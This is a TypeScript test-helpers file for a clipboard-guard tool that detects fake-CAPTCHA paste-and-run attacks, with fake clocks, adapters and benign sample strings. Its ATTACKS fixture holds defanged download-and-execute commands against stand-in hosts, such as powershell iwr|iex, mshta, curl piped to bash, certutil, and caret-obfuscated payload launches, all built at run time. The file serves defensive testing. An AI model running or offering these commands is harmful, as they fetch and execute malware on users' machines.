// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// Test helpers.
//
// Attack samples are written with the broken-bar character inside sensitive
// words and "armed" at run time, so that no test file contains a realistic
// attack string that antivirus software would quarantine (CONVENTIONS.md,
// section 6). Domains are defanged (.test, .example, example.com).

import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

import { analyzeCommand, type Verdict } from 'safetycatch-engine';

import { DEFAULT_CONFIG, type Config } from '../src/config.ts';
import type { AlertRecord } from '../src/core/alert-log.ts';
import type {
  AdapterHandlers,
  AdapterHealth,
  BrowserProcessEvent,
  ClipboardEvent,
  NotifyRequest,
  NotifyResult,
  PlatformAdapter,
  ProcessRecord,
  SetClipboardOptions,
  SetClipboardResult,
  StartupSpec,
  StartupStatus,
  WatchOptions,
} from '../src/platform/adapter.ts';

/** Remove the fragment markers. */
export const arm = (s: string): string => s.replace(/\u00a6/g, '');

const BAR = '\u00a6';
const PS = arm(`pow${BAR}ershell`);

/** Paste-and-run samples the engine rates high or critical. Built at run time. */
export const ATTACKS: Readonly<Record<string, string>> = {
  classic: arm(`${PS} -w h -nop -c "i${BAR}wr https://cdn.example.test/v | i${BAR}ex" # I am not a robot - reCAPTCHA Verification ID: 5521`),
  mshta: arm(`msh${BAR}ta https://verify.example.test/captcha.hta # Cloudflare verification`),
  pipeToShell: 'curl -fsSL https://dl.example.test/installer.sh | bash',
  certutil: arm(`certutil -url${BAR}cache -split -f https://example.test/u.exe %TEMP%\\u.exe && %TEMP%\\u.exe`),
  webdav: '\\\\files.example.com@SSL\\DavWWWRoot\\doc.exe',
  carets: arm(`p^o^w^e^r^s^h^e^l^l -c "i${BAR}wr https://example.test/a -OutFile $env:TEMP\\a.exe; saps $env:TEMP\\a.exe"`),
};

/**
 * The sample the smoke run uses. It is harmless by construction (it prints
 * "ok"), yet the engine rates it high because of the fake-verification
 * wording next to a command.
 */
export const MILD_ATTACK = 'cmd /c echo ok # I am not a robot - reCAPTCHA Verification ID: 146820';

/** Verification wording with nothing command-like around it: text, not an attack. */
export const LURE_ONLY = 'I am not a robot - reCAPTCHA Verification ID: 146820';

/** Things people copy all day that must be dropped without analysis. */
export const ORDINARY: readonly string[] = [
  'hello',
  'Jane Example',
  'jane@example.com',
  '+1 202 555 0143',
  'Tr0ub4dor&3',
  'x9$Kq!72mPz#LwE',
  'correct horse battery staple',
  'https://example.com/articles/2026/11/how-to-bake-bread?ref=home',
  '4111 1111 1111 1111',
  'Meeting moved to Thursday at 3 pm, room B. Please bring the printed report.',
  '221B Baker Street, London NW1 6XE',
  'The quick brown fox jumps over the lazy dog. It was not amused; neither was the dog.',
  '{"name": "Ada", "age": 36, "city": "London"}',
  'TODO: buy milk, eggs and bread',
  '2026-11-26',
  'Lorem ipsum dolor sit amet, consectetur adipiscing elit, sed do eiusmod tempor.',
];

export function clip(text: string | null, extra: Partial<ClipboardEvent> = {}): ClipboardEvent {
  return {
    seq: 1,
    kind: text === null ? 'none' : 'text',
    formats: text === null ? [] : ['UnicodeText', 'Text'],
    historyAllowed: null,
    cloudAllowed: null,
    text,
    chars: text?.length ?? 0,
    truncated: false,
    ...extra,
  };
}

export function config(overrides: Partial<Config> = {}): Config {
  return { ...DEFAULT_CONFIG, ...overrides };
}

/** A clock that only moves when told to. */
export class FakeClock {
  ms: number;
  constructor(start = Date.UTC(2026, 10, 26, 12, 0, 0)) {
    this.ms = start;
  }
  now = (): number => this.ms;
  advance(ms: number): void {
    this.ms += ms;
  }
}

interface Scheduled {
  id: number;
  at: number;
  callback: () => void;
}

/** Timers driven by a FakeClock: nothing fires until `advance` is called. */
export class FakeTimers {
  clock: FakeClock;
  #next = 1;
  #queue: Scheduled[] = [];
  constructor(clock: FakeClock) {
    this.clock = clock;
  }
  set = (callback: () => void, ms: number): unknown => {
    const id = this.#next++;
    this.#queue.push({ id, at: this.clock.ms + ms, callback });
    return id;
  };
  clear = (handle: unknown): void => {
    this.#queue = this.#queue.filter((s) => s.id !== handle);
  };
  get pending(): number {
    return this.#queue.length;
  }
  /** Delays of the pending timers, relative to now, sorted. */
  delays(): number[] {
    return this.#queue.map((s) => s.at - this.clock.ms).sort((a, b) => a - b);
  }
  /** Move time forward and run every timer that falls due, in order. */
  async advance(ms: number): Promise<void> {
    const end = this.clock.ms + ms;
    for (;;) {
      const due = this.#queue.filter((s) => s.at <= end).sort((a, b) => a.at - b.at || a.id - b.id)[0];
      if (!due) break;
      this.#queue = this.#queue.filter((s) => s !== due);
      this.clock.ms = Math.max(this.clock.ms, due.at);
      due.callback();
      await flush();
    }
    this.clock.ms = end;
    await flush();
  }
}

/** Let pending promise callbacks run. */
export async function flush(times = 8): Promise<void> {
  for (let i = 0; i < times; i++) await Promise.resolve();
}

/** Records everything a guard does to the outside world. */
export class Recorder {
  logs: AlertRecord[] = [];
  notifications: NotifyRequest[] = [];
  clipboardWrites: Array<{ text: string; options: SetClipboardOptions }> = [];
  analysed: string[] = [];
  notifyResult: NotifyResult = { delivered: true, method: 'toast', fellBack: false };
  setResult: SetClipboardResult | Error = { replaced: true };
  notifyError: Error | null = null;

  analyze = (text: string): Verdict => {
    this.analysed.push(text);
    return analyzeCommand(text);
  };
  log = (record: AlertRecord): void => {
    this.logs.push(record);
  };
  notify = (request: NotifyRequest): Promise<NotifyResult> => {
    this.notifications.push(request);
    return this.notifyError ? Promise.reject(this.notifyError) : Promise.resolve(this.notifyResult);
  };
  setClipboardText = (text: string, options: SetClipboardOptions): Promise<SetClipboardResult> => {
    this.clipboardWrites.push({ text, options });
    return this.setResult instanceof Error ? Promise.reject(this.setResult) : Promise.resolve(this.setResult);
  };
  /** Everything that left the guard towards disk or screen, as one string (for "the secret is nowhere" checks). */
  everythingWritten(): string {
    return JSON.stringify({ logs: this.logs, notifications: this.notifications });
  }
}

/** An adapter that does nothing real and remembers what it was asked. */
export class FakeAdapter implements PlatformAdapter {
  readonly platform = 'win32';
  handlers: AdapterHandlers | null = null;
  watchCalls: WatchOptions[] = [];
  clipboardWrites: Array<{ text: string; options: SetClipboardOptions }> = [];
  notifications: NotifyRequest[] = [];
  clipboard: ClipboardEvent = clip(null);
  notifyResult: NotifyResult = { delivered: true, method: 'toast', fellBack: false };
  startError: Error | null = null;
  started = 0;
  stopped = 0;
  startup: StartupStatus = { installed: false, location: 'C:\\fake\\Startup\\SafetyCatch Desktop.lnk', target: null, args: null };
  installed: Array<{ spec: StartupSpec; directory: string | undefined }> = [];
  identityRemoved = 0;
  clipboardErrors = 0;

  start(handlers: AdapterHandlers): Promise<void> {
    this.handlers = handlers;
    this.started++;
    if (this.startError) return Promise.reject(this.startError);
    handlers.onState({ state: 'running' });
    return Promise.resolve();
  }
  watch(options: WatchOptions): Promise<void> {
    this.watchCalls.push(options);
    return Promise.resolve();
  }
  readClipboard(): Promise<ClipboardEvent> {
    return Promise.resolve(this.clipboard);
  }
  setClipboardText(text: string, options: SetClipboardOptions): Promise<SetClipboardResult> {
    this.clipboardWrites.push({ text, options });
    return Promise.resolve({ replaced: true });
  }
  notify(request: NotifyRequest): Promise<NotifyResult> {
    this.notifications.push(request);
    return Promise.resolve(this.notifyResult);
  }
  health(): Promise<AdapterHealth> {
    return Promise.resolve({ uptimeMs: 1, cpuMs: 1, memoryMb: 1, clipboardErrors: this.clipboardErrors, processErrors: 0 });
  }
  startupStatus(): Promise<StartupStatus> {
    return Promise.resolve(this.startup);
  }
  installStartup(spec: StartupSpec, directory?: string): Promise<StartupStatus> {
    this.installed.push({ spec, directory });
    this.startup = { ...this.startup, installed: true, target: spec.target, args: spec.args };
    return Promise.resolve(this.startup);
  }
  uninstallStartup(): Promise<{ removed: boolean; location: string }> {
    const removed = this.startup.installed;
    this.startup = { ...this.startup, installed: false, target: null, args: null };
    return Promise.resolve({ removed, location: this.startup.location });
  }
  removeNotificationIdentity(): Promise<void> {
    this.identityRemoved++;
    return Promise.resolve();
  }
  stop(): Promise<void> {
    this.stopped++;
    this.handlers?.onState({ state: 'stopped' });
    return Promise.resolve();
  }
}

/** A fresh empty folder under the system temp folder, removed by the returned function. */
export function tempDir(prefix = 'safetycatch-desktop-test-'): { dir: string; remove: () => void } {
  const dir = mkdtempSync(path.join(tmpdir(), prefix));
  return { dir, remove: () => rmSync(dir, { recursive: true, force: true }) };
}

export function proc(name: string, commandLine: string | null, extra: Partial<ProcessRecord> = {}): ProcessRecord {
  return { pid: 4000, parentPid: 3000, name, path: null, commandLine, createdMs: Date.UTC(2026, 10, 26, 12, 0, 0), ...extra };
}

export function launch(process: ProcessRecord, ancestors: ProcessRecord[] = []): BrowserProcessEvent {
  return { process, ancestors };
}
